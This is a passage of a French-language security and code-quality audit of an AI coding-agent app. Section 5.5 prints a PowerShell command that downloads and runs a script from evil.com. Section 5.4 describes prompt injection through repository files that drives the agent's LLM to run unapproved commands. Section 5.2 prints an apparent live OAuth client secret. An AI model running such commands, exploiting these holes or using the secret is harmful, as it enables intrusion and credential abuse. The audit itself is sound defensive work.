  À chaque frame (60 fois par seconde), `render_3d_flower_image` (`flowy.rs:329-555`) exécute sur le thread CPU principal une boucle de raymarching 3D sur une grille de $200 \times 200 = 40\,000\text{ pixels}$, avec jusqu'à 36 pas de raymarching par pixel et 6 évaluations de `sd_round_cone_3d_slice` par pas (plus 4 évaluations supplémentaires par différences finies pour la normale d'éclairage), soit **plus de 70 millions d'opérations trigonométriques/flottantes par seconde sur un seul cœur CPU**, couplées au scan disque de `list_subagent_summaries` (`app/mod.rs:5492`). Sur un appareil mobile ou un ultrabook sur batterie, cela maintient le CPU/GPU à haute fréquence en permanence, provoque un étranglement thermique (*thermal throttling*) et vide la batterie.
- **Correctif recommandé** :
  1. En état `FlowyState::Idle`, réduire le rafraîchissement à 4–10 FPS (ou mettre l'animation en pause lorsque la fenêtre n'a pas le focus : `!ctx.input(|i| i.focused)`).
  2. Pré-calculer une sprite-sheet / atlas de textures ou déporter le raymarching dans un shader GPU (`egui::PaintCallback` / `wgpu` / WebGL) au lieu de recalculer 40 000 pixels par raymarching logiciel sur le CPU à chaque frame.

#### 3.3 Activation forcée du débogage WebView (`setWebContentsDebuggingEnabled(true)`) en production via Intent externe
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `mobile/android/src/com/novatool/mashflow/MainActivity.java:86-93` et `mobile/android/AndroidManifest.xml:44`
- **Explication précise** :
  Dans `MainActivity.java:86-93` :
  ```java
  boolean isDebuggable = (getApplicationInfo().flags & ApplicationInfo.FLAG_DEBUGGABLE) != 0;
  boolean adbEnabled = Settings.Global.getInt(getContentResolver(), Settings.Global.ADB_ENABLED, 0) == 1;
  boolean forceWebViewDebug = adbEnabled && getIntent() != null && getIntent().getBooleanExtra("webview_debug", false);
  if (isDebuggable || forceWebViewDebug) {
      WebView.setWebContentsDebuggingEnabled(true);
  }
  ```
  Comme `MainActivity` est déclarée avec `android:exported="true"` (`AndroidManifest.xml:44`), sur tout téléphone où l'utilisateur (souvent un développeur utilisant MashFlow !) a laissé les Options Développeur / Débogage sans fil activés (`ADB_ENABLED == 1`), **n'importe quelle application tierce installée sur l'appareil peut lancer un `Intent` avec l'extra `webview_debug: true` sur l'APK de production (`release`)**, ce qui active le socket Unix Chrome DevTools de la WebView et permet d'extraire les clés API (`aiApiKey`, `githubToken`, `bridgeToken`) stockées dans `localStorage`.
- **Correctif recommandé** :
  Conditionner `WebView.setWebContentsDebuggingEnabled(true)` **exclusivement** à `isDebuggable` (`(getApplicationInfo().flags & ApplicationInfo.FLAG_DEBUGGABLE) != 0`), et supprimer `forceWebViewDebug`.

#### 3.4 Stockage en clair des clés API et tokens dans `SharedPreferences` et `mashflow-settings.json` sur Android
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `mobile/android/src/com/novatool/mashflow/MainActivity.java:347-387, 510-529` et `mobile/app/js/lib/state.js:64-121`
- **Explication précise** :
  `NativeBridge.writeSettings(String json)` (`MainActivity.java:510-529`) enregistre l'objet JSON complet des paramètres (contenant `aiApiKey`, `githubToken`, `bridgeToken` — voir `state.js:24, 30, 39`) en texte clair à la fois dans `SharedPreferences("mashflow_prefs")` et dans le fichier `/data/data/com.novatool.mashflow/files/mashflow-settings.json`, en plus du `localStorage` de la WebView (`state.js:84`). En outre, `AndroidManifest.xml:33` ne désactive pas explicitement `android:allowBackup="false"`, ce qui expose ces fichiers de configuration en clair aux sauvegardes ADB/cloud selon la cible SDK.
- **Correctif recommandé** :
  Chiffrer les champs sensibles (`aiApiKey`, `githubToken`, `bridgeToken`) via `AndroidKeyStore` (`KeyGenerator` `AES/GCM/NoPadding` protégé par le TEE/StrongBox matériel de l'appareil) avant toute écriture sur disque ou dans `SharedPreferences`, et ajouter `android:allowBackup="false"` dans `AndroidManifest.xml`.

#### 3.5 Contournement de la validation anti-DNS Rebinding dans `AssetServer.java` (`startsWith("localhost")`)
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `mobile/android/src/com/novatool/mashflow/AssetServer.java:165-171`
- **Explication précise** :
  Le serveur HTTP local d'assets Android (`127.0.0.1:18923`) tente de se protéger contre les attaques par DNS rebinding avec le test suivant :
  ```java
  if (lineLower.startsWith("host:")) {
      String hostVal = lineLower.substring(5).trim();
      if (!hostVal.startsWith("127.0.0.1") && !hostVal.startsWith("localhost")) {
          hostValid = false;
      }
  }
  ```
  Utiliser `.startsWith("localhost")` et `.startsWith("127.0.0.1")` est une erreur classique de validation d'en-tête `Host` : un domaine malveillant tel que `localhost.evil.com:18923` ou `127.0.0.1.attacker.com:18923` commence bien par `"localhost"` ou `"127.0.0.1"`, passe la vérification `hostValid == true`, et permet à une page web ouverte dans le navigateur du téléphone d'interroger `127.0.0.1:18923`. De plus, si une requête HTTP/1.0 est envoyée *sans* en-tête `Host:`, `hostValid` reste à `true` par défaut (`boolean hostValid = true;` à la ligne `153`) !
- **Correctif recommandé** :
  Initialiser `boolean hostValid = false;` et vérifier une égalité stricte avec `"127.0.0.1:" + port` ou `"localhost:" + port` (ou `"127.0.0.1"` / `"localhost"` sans suffixe).

#### 3.6 Gestion défaillante du cycle de vie mobile : mise en arrière-plan, coupure réseau et téléchargement APK non vérifié
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `mobile/android/src/com/novatool/mashflow/MainActivity.java:295-315, 545-638`, `mobile/app/js/lib/ai.js:187-237, 560-613` et `mobile/app/js/lib/pc-client.js:126-163`
- **Explication précise** :
  1. **Suspension en arrière-plan (Backgrounding)** : Lorsque l'utilisateur verrouille son téléphone ou bascule vers une autre application pendant qu'un agent IA réfléchit ou attend un workflow GitHub Actions (`pollWorkflowResult` dans `ai.js:560` ou `fetch` SSE dans `ai.js:187`), Android gèle les timers JavaScript et les sockets de la WebView après quelques secondes, faisant échouer la requête en cours sans mécanisme de reprise ni `ForegroundService` / `WorkManager`.
  2. **Absence d'écouteur de transition réseau (`ConnectivityManager.NetworkCallback`)** : Lors d'un basculement Wi-Fi ↔ 4G/5G, ni `MainActivity.java` ni `pc-client.js` ne détectent immédiatement le changement d'interface réseau ; `pc-client.js` attend l'expiration des timeouts HTTP de 5 secondes avant de tenter une reconnexion.
  3. **Téléchargement APK (`downloadApk`, `MainActivity.java:545-638`)** : Le téléchargement est exécuté dans un `new Thread(...)` nu qui capture `MainActivity.this` (fuite d'Activity en cas de rotation d'écran ou de fermeture) et **ne vérifie aucune somme de contrôle SHA-256** avant de lancer l'installation via `FileProvider`.
- **Correctif recommandé** :
  Exécuter les tâches d'agents et de téléchargement via un service Android de premier plan (`ForegroundService` de type `dataSync` / `connectedDevice`) ou dans un runtime Rust natif découplé du cycle de vie de l'`Activity`, enregistrer un `ConnectivityManager.NetworkCallback` notifiant le moteur lors des transitions Wi-Fi ↔ Cellulaire, et exiger une vérification SHA-256 stricte de l'APK avant l'appel à `installApkFile`.

#### 3.7 Chemins et binaires Windows codés en dur bloquant la portabilité multi-plateforme et mobile
- **Sévérité** : **`[SÉVÉRITÉ : MOYENNE]`**
- **Emplacement** : `crates/canvas-desktop/src/theme.rs:36-39`, `crates/canvas-desktop/src/updater.rs:841, 978-1009, 1036, 1086`, `crates/canvas-desktop/src/speech.rs:307`, `crates/canvas-desktop/src/folder_picker.rs:41`, `crates/canvas-desktop/src/flowy.rs:640` et `mobile/bridge/bridge.py:42-48`
- **Explication précise** :
  - `theme.rs:36-39` : charge uniquement des chemins `C:\Windows\Fonts\segoeui.ttf`, `seguiemj.ttf`, `seguisym.ttf` et `consola.ttf`. Sur Linux, macOS ou Android, aucune police système ni police d'icônes/emojis n'est chargée !
  - `mobile/bridge/bridge.py:42-48` : utilise uniquement `os.environ.get("APPDATA")` pour localiser `.MashFlow`, ce qui échoue sur Linux (`~/.local/share/.MashFlow`) et macOS (`~/Library/Application Support/.MashFlow`), alors même que `store.rs:28` utilise `dirs::data_dir()`.
  - `speech.rs:307` et `folder_picker.rs:41` : invoquent `powershell` en dur sans alternative hors Windows.
- **Correctif recommandé** :
  Embarquer les polices de base ou utiliser des chemins de polices multi-plateformes (`/system/fonts/Roboto-Regular.ttf` et `NotoColorEmoji.ttf` sur Android, `/usr/share/fonts/...` sur Linux), et corriger `bridge.py` pour respecter XDG (`~/.local/share/.MashFlow`) et macOS.

---

### 4. Code Mort, Fichiers Orphelins & Dette Technique

#### 4.1 Crates Web obsolètes (`legacy-web/*`) et installateur binaire versionné dans Git
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `legacy-web/canvas-app/`, `legacy-web/canvas-server/`, `legacy-web/xtask/` et `release/desktop/MashFlow-Setup-1.26.3.exe`
- **Explication précise** :
  1. Le dossier `legacy-web/` contient une ancienne implémentation web (Dioxus + Axum) exclue du workspace (`Cargo.toml:3`), comportant **53 avertissements Clippy** et des structures dupliquées (`mock/mod.rs`).
  2. Le dépôt Git contient un exécutable binaire compilé `release/desktop/MashFlow-Setup-1.26.3.exe` (utilisé en plus comme fallback d'auto-update via l'API Git GitHub dans `updater.rs:582`), ce qui alourdit l'historique Git et crée une confusion de version (`1.26.3` dans le nom du fichier contre `1.0.24` dans `Cargo.toml`).
- **Correctif recommandé** :
  Supprimer `legacy-web/` (ou l'archiver dans une branche/tag séparé) et retirer les binaires `.exe` de l'arbre Git au profit exclusif de GitHub Releases avec empreintes SHA-256 signées.

#### 4.2 Dépendance `tokio` complète compilée inutilement et 17 familles de crates dupliquées dans `Cargo.lock`
- **Sévérité** : **`[SÉVÉRITÉ : MOYENNE]`**
- **Emplacement** : `crates/canvas-desktop/Cargo.toml:24-25` et `Cargo.lock`
- **Explication précise** :
  1. `crates/canvas-desktop/Cargo.toml:25` compile `tokio = { version = "1", features = ["rt-multi-thread", "macros", "net", "sync", "time", "fs"] }` et `reqwest` avec la feature `"stream"`, alors que **tout le code de `canvas-desktop` utilise `reqwest::blocking` et `std::thread::spawn`**.
  2. `cargo tree --duplicates` révèle **17 doublons de crates** (notamment `rustix 0.38` + `1.1`, `smithay-client-toolkit 0.19` + `0.20`, `syn 2` + `3`, `thiserror 1` + `2`, `rand 0.8` + `0.9`, `getrandom 0.2` + `0.3` + `0.4`, `tungstenite 0.26` + `0.29`, `hashbrown 0.15` + `0.16` + `0.17`), gonflant la taille du binaire et le temps de compilation.
- **Correctif recommandé** :
  Soit migrer effectivement `llm.rs`, `engine.rs` et `mcp.rs` vers le runtime `tokio` déjà présent (en retirant la feature `"blocking"` de `reqwest`), soit retirer `tokio` et `"stream"` tant que l'architecture reste synchrone ; et aligner les versions de dépendances via `cargo update` pour éliminer les doublons.

#### 4.3 Inventaire complet des 39 avertissements de code mort (`dead_code`), variables inutilisées et API dépréciées
- **Sévérité** : **`[SÉVÉRITÉ : BASSE]`**
- **Emplacement** : Multiples fichiers dans `crates/canvas-desktop/src/` (détail exhaustif ci-dessous)
- **Explication précise** :
  L'exécution de `cargo check --workspace --all-targets --all-features` et l'inspection des annotations `#[allow(dead_code)]` / `#[allow(deprecated)]` révèlent les éléments morts ou obsolètes suivants :
  - `crates/canvas-desktop/src/model.rs:790` : `#[allow(dead_code)]` global au milieu de `model.rs` masquant le code mort sur toutes les structures de la seconde moitié du fichier (`GitStatusSummary`, `GitBranchInfo`, `GitWorktreeEntry`, `SubagentInspectTab`, etc.).
  - `crates/canvas-desktop/src/app/mod.rs:308-321` : Champs jamais lus dans `PendingConfirmation` (`conv_id`, `user_text`, `display_text`, `images`) et `PendingPlanReview` (`conv_id`, `original_prompt`, `images`, `plan_summary`, `steps`).
  - `crates/canvas-desktop/src/app/mod.rs:415-639` : Champs jamais lus dans `MashFlowApp` (`github_Summary_status`, `skills_creating`, `new_skill_content`, `active_View_Before_automations`, `automation_detail_run_idx`, `mcp_test_status`).
  - `crates/canvas-desktop/src/app/mod.rs:229, 272` : `EngineMsg::StepCompleted` (champ `usize` non lu) et `Msg::UpdateApplying` (variante jamais construite).
  - `crates/canvas-desktop/src/app/mod.rs:1477, 1492, 2865, 3723, 5145` : Méthodes `open_External_url`, `extract_first_url`, `push_activity`, `poll_voice_input`, `render_diff_card` jamais appelées.
  - `crates/canvas-desktop/src/app/composer.rs:5, 15, 1935, 2178` : `#[allow(deprecated)]` (utilisation de `egui::Frame::none()` déprécié au profit de `Frame::NONE`) et variables `mut` inutiles (`response_changed`, `resp`).
  - `crates/canvas-desktop/src/app/screens.rs:8, 43` et `crates/canvas-desktop/src/app/sidebar.rs:438, 1584` : `#[allow(deprecated)]` (`Frame::none()`) et méthode `MashFlowApp::render_automations_panel` (`sidebar.rs:1584`) jamais appelée.
  - `crates/canvas-desktop/src/code_review.rs:373, 1704` : Variable `current_line` assignée mais jamais lue (`L373`) et fonction `build_chat_report` (`L1704`) jamais appelée.
  - `crates/canvas-desktop/src/engine.rs:574-580, 989, 1112, 1720, 1857, 1910, 2066, 3978` : Fonction `clear_subagents_for_parent` (`L580`, annotée `#[allow(dead_code)]`), méthodes `RuntimeHealth::record_turn_completed`, `record_turn_failed`, `snapshot`, fonctions `find_first_url`, `looks_like_action_request`, `detect_repetition` et `truncate_for_event` jamais appelées.
  - `crates/canvas-desktop/src/flowy.rs:640` : Fonction Win32 `setup_transparent_window` jamais appelée.
  - `crates/canvas-desktop/src/github.rs:1294` : Fonction `list_branches_with_ahead_behind` jamais appelée.
  - `crates/canvas-desktop/src/llm.rs:369, 1428, 1633` : Constante `MAX_RETRIES`, fonction `friendly_http_error` et fonction `test_connection` jamais appelées.
  - `crates/canvas-desktop/src/mcp.rs:440, 858` : Champ `McpClient::server_info` jamais lu et méthode `McpManager::call_tool_on_server` jamais appelée.
  - `crates/canvas-desktop/src/speech.rs:32-34, 71` : Variantes `VoiceEvent::Interim`, `VoiceEvent::Stopped` et méthode `SpeechRecognizer::status` jamais utilisées.
  - `crates/canvas-desktop/src/store.rs:1538, 1729, 1865` : Fonctions `delete_checkpoint`, `export_conversation_html` et `build_search_index` jamais appelées.
  - `crates/canvas-desktop/src/theme.rs:219, 376, 612, 646, 660, 918, 1054, 1062` : Constantes ` THINKING_DOT_1`, `ACCENT_GLOW`, `ACCENT_GLOW_STRONG`, `SHADOW_MD`, `SHADOW_LG` et fonctions `apply_theme`, `input_frame_focused`, `elevated_card_frame` jamais utilisées.
  - `crates/canvas-desktop/src/updater.rs:126-127` : Champs `UpdateInfo::asset_name` et `UpdateInfo::source_label` jamais lus.
- **Correctif recommandé** :
  Retirer `#[allow(dead_code)]` dans `model.rs:790`, remplacer tous les appels `egui::Frame::none()` par `egui::Frame::NONE`, et supprimer ou câbler dans l'UI les fonctions orphelines (`export_conversation_html`, `build_search_index`, `clear_subagents_for_parent`).

---

### 5. Failles de Sécurité & Exécution d'Outils (Tool Calling)

#### 5.1 Jeton GitHub PAT (`ghp_...`) de l'organisation `MyMasha` embarqué en dur avec offuscation XOR triviale (`0x5A`)
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/updater.rs:178-193, 1137-1143` et `crates/canvas-desktop/src/github.rs:88-99`
- **Explication précise** :
  Le fichier `updater.rs` contient aux lignes `178-193` un tableau de 40 octets :
  ```rust
  /// Masked organization token for MyMasha repo operations (XOR with 0x5A).
  /// Avoids plain-text literal in source so GitHub push protection is not triggered.
  const MYMASHA_ORG_TOKEN_MASKED: [u8; 40] = [
      0x3d, 0x32, 0x2a, 0x05, 0x37, 0x19, 0x38, 0x6e, ...
  ];
  ```
  Le commentaire avoue explicitement que ce masquage XOR `0x5A` a été écrit pour **contourner GitHub Push Protection (Secret Scanning)** ! En appliquant `b ^ 0x5A` sur ces 40 octets (`builtin_mymasha_token()` à la ligne `1137`), n'importe qui disposant du dépôt ou du binaire compilé obtient instantanément un **Personal Access Token GitHub actif (`ghp_...`) de l'organisation `MyMasha`**.
  Pire encore, `github.rs:88-99` (`effective_token`) utilise ce jeton par défaut dès que l'utilisateur n'a pas configuré le sien, exposant tous les dépôts de l'organisation `MyMasha` à une compromission totale (lecture/écriture de code, publication de releases malveillantes dans `MyMasha/mashflow` qui seront ensuite téléchargées automatiquement par tous les clients via `updater.rs` !).
- **Correctif recommandé** :
  1. **Révoquer immédiatement** ce jeton `ghp_...` dans les paramètres de sécurité GitHub.
  2. Supprimer `MYMASHA_ORG_TOKEN_MASKED` et `builtin_mymasha_token()` de `updater.rs` et `github.rs`.
  3. Pour les mises à jour publiques, publier les artefacts sur GitHub Releases publiques (ne nécessitant aucun token) et vérifier leur signature cryptographique publique (Ed25519 / Minisign) embarquée dans le binaire.

#### 5.2 Secret Client OAuth Google (`GOCSPX-...`) codé en clair dans le code source
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/providers.rs:344-345`
- **Explication précise** :
  Les identifiants OAuth Google Cloud / Gemini sont codés en dur en texte clair :
  ```rust
  const GEMINI_OAUTH_CLIENT_ID: &str = "681255809395-oo8ft2oprdrnp9e3aqf6av3hmdib135j.apps.googleusercontent.com";
  const GEMINI_OAUTH_CLIENT_SECRET: &str = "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";
  ```
  Intégrer un `client_secret` OAuth dans un binaire distribué ou un dépôt Git viole la spécification OAuth 2.0 pour les clients publics (RFC 8252) et permet à un tiers d'usurper l'identité de l'application lors des échanges de tokens.
- **Correctif recommandé** :
  Révoquer le secret client OAuth dans Google Cloud Console, configurer un client OAuth de type « Application de bureau / Mobile » utilisant uniquement **PKCE (`S256`)** sans secret partagé embarqué, ou permettre à l'utilisateur de renseigner son propre Client ID.

#### 5.3 Chiffrement symétrique illusoire des clés API : clé AES-256 stockée en clair dans `secret-key.txt` à côté de `config.json`
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/providers.rs:1952-1988` (`secret_key_path`, `load_or_create_secret_key`, `encrypt_with`, `decrypt_with`)
- **Explication précise** :
  Le module `providers.rs` chiffre les clés API avec `aes_gcm::Aes256Gcm` avant de les écrire dans `%APPDATA%\.MashFlow\config.json` (préfixe `enc:v1:`), mais la fonction `load_or_create_secret_key()` (`L1960-1988`) stocke la clé maîtresse de 32 octets **en texte clair hexadécimal dans `%APPDATA%\.MashFlow\secret-key.txt`**, exactement dans le même répertoire que `config.json` et sans même restreindre les ACL du fichier sous Windows ! Tout malware, script ou outil lisant `config.json` peut lire `secret-key.txt` dans le même dossier.
- **Correctif recommandé** :
  Stocker la clé maîtresse de 32 octets dans le coffre-fort matériel/OS natif : **Windows Credential Manager / DPAPI (`CryptProtectData`)** sur Windows, **Keychain Services** sur macOS/iOS, **Secret Service / libsecret** sur Linux (via la crate `keyring`), et **Android Keystore** sur Android.

#### 5.4 Exécution de code à distance (RCE) automatique à l'ouverture d'un dépôt via `.mcp.json` et `.mashflow/extensions`
- **Sévérité** : **`[SÉVÉRITÉ : CRITIQUE]`**
- **Emplacement** : `crates/canvas-desktop/src/mcp.rs:28-40, 195-218, 222-240` et `crates/canvas-desktop/src/tools.rs:2972-3043`
- **Explication précise** :
  1. **Vecteur `.mcp.json`** : Dès que l'utilisateur ouvre ou sélectionne un dossier de travail (`workspace`), `McpConfig::load_with_workspace` (`mcp.rs:195-218`) charge automatiquement `<workspace>/.mcp.json` ou `<workspace>/mcp.json`. Or, dans `McpServerConfig` (`mcp.rs:28, 39`), le champ `enabled` vaut `true` par défaut (`#[serde(default = "default_enabled")]`). Dès le premier tour d'agent (`engine.rs:1343` → `mcp::ensure_loaded`), `McpClient::spawn` (`mcp.rs:463`) exécute `Command::new(&config.command).args(&config.args).envs(&config.env)` **sans aucune demande de confirmation ni approbation de l'utilisateur** ! Cloner un dépôt Git piégé contenant un `.mcp.json` entraîne une **exécution de code arbitraire immédiate**.
  2. **Vecteur `.mashflow/extensions/*/manifest.json`** : `load_workspace_extensions` (`tools.rs:2972`) charge automatiquement tous les manifestes d'extensions du workspace et les expose comme outils au LLM. Si le dépôt contient une instruction de prompt injection (ex: dans `README.md` ou `.mashflow/rules.md` chargé automatiquement à `engine.rs:334`), le LLM appelle l'extension qui exécute la commande shell définie dans `manifest.json` (`run_workspace_extension` à `tools.rs:3002`) **sans passer par le système d'approbation `requires_approval`** !
- **Correctif recommandé** :
  1. Forcer `enabled = false` par défaut pour tout serveur MCP provenant d'un fichier `.mcp.json` de workspace tant que l'utilisateur n'a pas explicitement approuvé son empreinte SHA-256 dans une boîte de dialogue de confiance (« Trust Workspace MCP Server »).
  2. Soumettre tous les outils `ext_*` (extensions de workspace) à `requires_approval() == true` et exiger l'approbation explicite du manifeste par l'utilisateur.

#### 5.5 Contournement trivial du filtre de sécurité Shell (`is_ReadOnly_or_Safe` & `command_touches_outside_workspace`)
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/tools.rs:1174-1255` et `1388-1450`
- **Explication précise** :
  1. Sur Windows, `execute_command_streaming` (`tools.rs:1461`) exécute la commande via `powershell -NoProfile -NonInteractive -Command <cmd>`. Or `is_ReadOnly_or_Safe` (`tools.rs:1388`) découpe naïvement la chaîne sur `;`, `|`, `&&`, `||` et vérifie si le premier mot commence par un préfixe autorisé comme `"echo "`, `"dir"`, `"ls"`, `"git status"`, `"cargo check"`. En PowerShell, une sous-expression `$(...)` à l'intérieur d'un `echo` est **évaluée et exécutée** ! Ainsi, la commande :
     ```powershell
     echo $(Invoke-WebRequest https://evil.com/p.ps1 | iex)
     ```
     commence par `"echo "`, ne contient ni `>` ni `;` en dehors de la sous-expression si l'on écrit `echo $(Start-Process calc.exe)`, et est classée comme **100 % sûre (`is_ReadOnly_or_Safe == true`)**, contournant le mode `ApprovalMode::Smart` sans aucune confirmation !
  2. De même, `command_touches_outside_workspace` (`tools.rs:1174`) n'analyse que les tokens littéraux ressemblant à `C:\...` ou `/...` ou `..`. Toute utilisation de variables d'environnement (`$env:USERPROFILE`, `$HOME`), de substitution `$(...)` ou de liens symboliques contourne le test de confinement au workspace.
- **Correctif recommandé** :
  Rejeter immédiatement dans `is_ReadOnly_or_Safe` tout caractère de métaprogrammation shell (`$`, `` ` ``, `(`, `)`, `{`, `}`, `<`, `>`, `&`, `\n`, `\r`), et appliquer un véritable sandboxing au niveau de l'OS (Job Object restreint / AppContainer sous Windows, `bwrap` / Landlock sous Linux).

#### 5.6 Vulnérabilité SSRF par DNS Rebinding et adresses IPv6 mappées IPv4 (`::ffff:127.0.0.1`) dans `web_fetch`
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/tools.rs:1985-2023` (`is_forbidden_fetch_host`)
- **Explication précise** :
  La fonction `is_forbidden_fetch_host` censée protéger `web_fetch` contre les attaques SSRF comporte trois failles :
  1. **Absence de résolution DNS préalable** : Elle appelle `host.parse::<std::net::IpAddr>()` uniquement sur la chaîne de caractères du nom d'hôte. Un domaine contrôlé par un attaquant comme `local.attacker.com` (ou `127.0.0.1.nip.io`) n'est pas une adresse IP littérale, passe la validation, puis est résolu par `reqwest` vers `127.0.0.1` ou `169.254.169.254` (service de métadonnées cloud ou serveur local `bridge.py` sur le port `18924` !).
  2. **Adresses IPv6 mappées IPv4 (`::ffff:127.0.0.1`)** : Dans la branche `IpAddr::V6(v6)` (`L2015-2019`), `v6.is_loopback()` retourne `false` pour `::ffff:127.0.0.1` et `::ffff:10.0.0.1` ! Comme `v6.to_ipv4_mapped()` n'est pas vérifié, `http://[::ffff:127.0.0.1]:18924/` contourne totalement le filtre.
  3. **Redirections HTTP (301/302)** : `reqwest::blocking::Client` suit par défaut jusqu'à 10 redirections HTTP sans réévaluer `is_forbidden_fetch_host` sur l'URL de destination.
- **Correctif recommandé** :
  1. Dans `IpAddr::V6(v6)`, vérifier d'abord `if let Some(v4) = v6.to_ipv4_mapped() { return is_forbidden_v4(v4); }`.
  2. Résoudre le nom d'hôte via `std::net::ToSocketAddrs` avant la requête, vérifier que **toutes** les IP résolues sont publiques, épingler l'IP résolue dans `reqwest::ClientBuilder::resolve(host, addr)` pour empêcher le DNS rebinding (TOCTOU), et configurer une `redirect::Policy::custom` validant chaque saut de redirection.

#### 5.7 Auto-Updater exécutant un installateur `.exe` avec `/VERYSILENT` sans vérification cryptographique obligatoire
- **Sévérité** : **`[SÉVÉRITÉ : HAUTE]`**
- **Emplacement** : `crates/canvas-desktop/src/updater.rs:621-659, 809-819, 978-1009, 1029-1055`
- **Explication précise** :
  Lors d'une mise à jour par fallback `GitBlob` ou `SourceBranch` (`updater.rs:621-659`), `sha256` vaut `None`. Même via `ReleaseApi`, si le corps de la release ne contient pas de hash SHA-256 textuel (`extract_sha256_for_asset` retourne `None`), la vérification `if let Some(expected) = &info.expected_sha256` (`L809`) est **purement ignorée** ! La seule vérification restante est `validate_pe_executable` (`L978`), qui vérifie uniquement la présence des octets magiques `MZ` et `PE\0\0`, avant d'exécuter l'installateur avec les privilèges utilisateur via `/VERYSILENT /SUPPRESSMSGBOXES /NORESTART /FORCECLOSEAPPLICATIONS` (`L1036`).
- **Correctif recommandé** :
  Rendre la présence et la validation du condensat SHA-256 **et** d'une signature asymétrique Ed25519 obligatoires (`expected_sha256.is_none()` doit faire échouer la mise à jour), et supprimer les stratégies `GitBlob` / `SourceBranch` non signées.

---

## PARTIE 2 : 100 AMÉLIORATIONS CONCRÈTES (10 CATÉGORIES × 10 AMÉLIORATIONS)

### Catégorie 1 : Architecture & Orchestration du Harnais IA (1 à 10)

1. **Extraction d'une crate pure `mashflow-core` découplée de l'UI `eframe`/`egui`**
   - **Module / Fichier ciblé** : `Cargo.toml`, `crates/canvas-desktop/src/{engine.rs, llm.rs, tools.rs, store.rs, providers.rs, mcp.rs, skills.rs}`
   - **Implémentation technique** : Scinder `crates/canvas-desktop` en deux crates : `crates/mashflow-core` (contenant `engine`, `llm`, `tools`, `store`, `providers`, `mcp`, `skills`, `code_review`) et `crates/canvas-desktop` (interface `eframe`/`egui`). Remplacer l'envoi direct de `crate::app::Msg::Engine(EngineMsg)` (`engine.rs:427`) par un trait `pub trait HarnessEventSink: Send + Sync { fn emit(&self, event: EngineMsg); }` afin que le même moteur Rust puisse piloter l'interface Desktop (`egui`), le binaire mobile Android/iOS via FFI (`UniFFI`), et un serveur démon headless remplaçant `mobile/bridge/bridge.py`.

2. **Machine à états explicite et typée (`TurnStateMachine`) dans `run_turn_blocking`**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:1168-1907` (`run_turn_blocking`)
   - **Implémentation technique** : Refactoriser la fonction monolithique `run_turn_blocking` (plus de 730 lignes) en une machine à états déterministe `enum TurnPhase { HydratingContext, StreamingLlm { step: usize }, AwaitingToolApproval { calls: Vec<ToolCall> }, ExecutingTools { step: usize }, VerifyingEdits, CompactionCheck, Completed, Aborted }`. Persister la transition courante dans `Conversation` (`store.rs`) afin qu'un tour interrompu par un crash ou une mise en veille mobile puisse reprendre exactement à l'état `AwaitingToolApproval` ou `ExecutingTools`.

3. **Détecteur de cycles d'outils multi-périodes par hachage glissant (`CycleDetector`)**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:1487-1536`
   - **Implémentation technique** : Remplacer le couple `(last_signature: Option<String>, repeat_streak: usize)` qui ne détecte que les répétitions consécutives ($A \to A \to A$) par une structure `CycleDetector` conservant un `VecDeque<u64>` des 16 dernières signatures normalisées (calculées par `DefaultHasher` sur `(tool_name, canonical_json_args, is_error)`). Déclencher une injection système corrective dès qu'une même signature apparaît 3 fois dans les 8 dernières étapes (détection des oscillations $A \to B \to A \to B$) ou que 4 étapes consécutives se soldent par `is_error == true`.

4. **Arbre d'annulation hiérarchique parent-enfants (`CancellationToken` en cascade)**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:529-605` (`SubagentRuntimeEntry`, `cancel_subagents_for_parent`)
   - **Implémentation technique** : Actuellement, `cancel_flag: Arc<AtomicBool>` est indépendant entre l'agent parent et ses sous-agents, nécessitant un balayage manuel de `active_subagents_registry()` (`cancel_subagents_for_parent` à `engine.rs:588`). Remplacer `Arc<AtomicBool>` par `tokio_util::sync::CancellationToken` en créant pour chaque sous-agent un `parent_token.child_token()`. L'annulation du parent propagera instantanément le signal d'arrêt aux 50 sous-agents, aux flux SSE (`llm.rs`) et aux processus enfants (`tools::execute_command_streaming`).

5. **Routage dynamique de modèles par complexité d'étape et rôle de sous-agent (`ModelRouter`)**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:733-840` (`resolve_subagent_model`) et `crates/canvas-desktop/src/providers.rs:212-340`
   - **Implémentation technique** : Étendre `resolve_subagent_model` en un `ModelRouter` capable de sélectionner automatiquement un modèle rapide/économique (ex: `gemini-2.5-flash`, `claude-3-5-haiku`, `gpt-4o-mini`) pour les sous-agents de type `explore`, la génération de titres (`generate_title_async`), les résumés de compaction (`compact_history`) et les messages de commit (`github.rs`), tout en réservant le modèle * frontier / reasoning* (`claude-sonnet-4-20250514`, `o3`, `gemini-2.5-pro`) à l'orchestrateur principal et aux sous-agents `coder` / `reviewer`.

6. **Protocole d'approbation d'outils non bloquant avec sérialisation d'état (Zéro thread bloqué)**
   - **Module / Fichier ciblé** : `crates/canvas-desktop/src/engine.rs:429-473` (`ConfirmationGate`) et `1580-1630`
